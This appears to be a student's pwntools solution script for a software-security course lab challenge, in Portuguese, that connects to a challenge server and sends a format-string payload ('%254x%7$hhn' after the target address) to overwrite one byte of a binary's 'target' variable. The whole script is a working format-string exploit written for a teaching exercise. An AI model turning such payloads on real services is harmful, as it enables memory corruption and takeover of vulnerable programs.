from pwn import *

SERVER = "challenges.pedroadao.org"
PORT = 25195

s = remote(SERVER, PORT, timeout=9999) # Estabilish the connection.

elf = ELF("/home/gustavo17/Documents/Segurança de Software (VSDD)/LAB 7/05_write_specific_byte")
target_address = elf.symbols['target']

# Uso o p32() para inverter o endereço.
msg = p32(target_address + 3) +b'%254x' b'%7$hhn'   # Little-endian Em x86 o byte menos siguinificativo vem primeiro, então o endereço fica invertido.

s.sendline(msg)
resposta = s.recvall()

print(resposta)